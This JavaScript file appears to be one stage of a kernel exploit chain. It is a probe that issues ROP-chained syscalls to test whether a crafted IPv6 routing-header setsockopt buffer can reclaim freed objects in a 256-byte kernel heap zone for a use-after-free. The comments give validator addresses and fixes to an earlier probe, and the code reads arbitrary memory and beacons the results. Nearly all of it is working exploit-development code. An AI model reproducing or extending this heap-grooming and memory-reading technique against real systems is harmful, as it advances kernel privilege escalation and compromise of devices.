// Finding 7 (stage 1c) — RE-ADJUDICATE whether setsockopt(IPV6_RTHDR) is a live
// 256-zone reclaim carrier. Supersedes dce_f7probe2.js, which was wrong twice:
//   (1) It assumed syscall returns are -errno; they are NOT. The chain enters
//       libkernel close()+7 (a cerror stub), so EVERY syscall error returns -1
//       with the real errno in TLS. So probe2's "-1 => EPERM" was unfounded.
//   (2) It wrote segleft=0, but the kernel validator (ip6_setpktopt, 0x80841c03..
//       0x80841c12, verified) REQUIRES segleft == ip6r_len/2 else EINVAL(22). So
//       both of probe2's buffers were malformed -> guaranteed EINVAL, which -1
//       made indistinguishable from EPERM. There is NO priv_check in the RTHDR
//       path (the 0x1f9 gate is on HOPOPTS/DSTOPTS/NEXTHOP only).
//
// This probe sends a CORRECTLY-FORMED RTHDR and reads the TRUE errno via errno_fn
// (= &errno; boot.js resolves it, no probe used it before). Decisive outcomes:
//   r152 == 0                 -> RTHDR ACCEPTED: 256-zone carrier ALIVE (F7 gate-1 revived)
//   r152 == -1, errno == 1    -> EPERM: genuinely policy-gated, carrier dead
//   r152 == -1, errno == 22   -> EINVAL: still malformed, retune segleft/len
//   r152 == -1, errno == 42   -> ENOPROTOOPT ; 13 EACCES ; 38 ENOTSUP ; else report
// Safe: no dce, no race. Swap over payload.js (back up the current one FIRST to a
// unique name, e.g. cp payload.js payload.$(date +%s).bak.js — do NOT use payload.bak.js).

const SYS_SOCKET = 0x61;
const SYS_SETSOCKOPT = 0x69;
const IPPROTO_IPV6 = 41;
const IPV6_UNICAST_HOPS = 4; // simple int option, non-priv — the control
const IPV6_RTHDR = 51;

let f7c = null;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function mk_rthdr(L, ip6r_len) {
  const b = malloc(L);
  for (let i = 0; i < L; i += 8) write64(b + i, 0);
  write8(b + 0, 0); // ip6r_nxt
  write8(b + 1, ip6r_len); // ip6r_len: even, nonzero; L must == (ip6r_len+1)*8
  write8(b + 2, 0); // ip6r_type: 0
  write8(b + 3, ip6r_len >> 1); // ip6r_segleft: MUST == ip6r_len/2 (verified 0x80841c0f)
  return b;
}

function poc_run() {
  const backing = native_context.stage.backing;

  const hopval = malloc(4);
  write32(hopval, 64);

  // L=152 -> ip6r_len=0x12 (18), segleft=9 -> lands in the "256" kmem bucket (= dce 0x98 softc zone)
  const rthdr152 = mk_rthdr(152, 0x12);

  // slots: 0 getpid, 1 socket, 2 hops_set(control), 3 rthdr152_set, 4 errno_ptr
  const sock = poc_syscall(SYS_SOCKET, [28, 2, 0]);
  sock.socket = true;
  const hset = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_UNICAST_HOPS, hopval, 4]);
  hset.fd = true;
  const r152 = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_RTHDR, rthdr152, 152]);
  r152.fd = true;
  // errno_fn() returns &errno for the ROP thread; call it immediately AFTER the RTHDR
  // setsockopt so TLS errno still reflects that call (errno_fn itself never sets errno).
  const errcall = { address: native_context.targets.errno_fn, args: [] };

  f7c = { ready: true };
  return [sock, hset, r152, errcall];
}

function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '13': 'EACCES', '14': 'EFAULT', '22': 'EINVAL', '38': 'ENOTSUP', '42': 'ENOPROTOOPT' };
  return m['' + n] || `errno=${n}`;
}

function poc_main() {
  if (!f7c) {
    beacon('F7C', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const s = slot(1);
  const hset = slot(2);
  const r152 = slot(3);
  const errptr = stage_view.getBigUint64(RESULT_OFF + 4 * 8, true);

  let errno_val = null;
  if (r152 === -1 && errptr > 0x1000n) {
    try {
      errno_val = read_uint32(read_memory(errptr, 4, 'F7C_ERRNO'), 0);
    } catch (e) {
      errno_val = `read-failed:${e && e.message}`;
    }
  }

  beacon('F7C', `socket=${s} hops_set=${hset} rthdr152=${r152} errno_ptr=0x${errptr.toString(16)} errno=${errno_val}(${typeof errno_val === 'number' ? errname(errno_val) : 'n/a'})`);
  flush_beacons();

  let verdict;
  if (s < 0) verdict = 'AF_INET6 socket blocked';
  else if (hset !== 0) verdict = 'IPv6 setsockopt blocked broadly (control HOPS failed) — IPv6-option reclaim dead';
  else if (r152 === 0) verdict = 'RTHDR ACCEPTED (ret 0) — 256-zone reclaim carrier ALIVE; F7 gate-1 revived';
  else if (errno_val === 1) verdict = 'RTHDR EPERM — genuinely policy-gated; carrier dead, need another 256-zone object';
  else if (errno_val === 22) verdict = 'RTHDR EINVAL — buffer still malformed; retune segleft/len';
  else verdict = `RTHDR rejected ret=${r152} errno=${errno_val}(${typeof errno_val === 'number' ? errname(errno_val) : '?'}) — inspect`;
  beacon('F7C', `VERDICT ${verdict}`);
  flush_beacons();
}
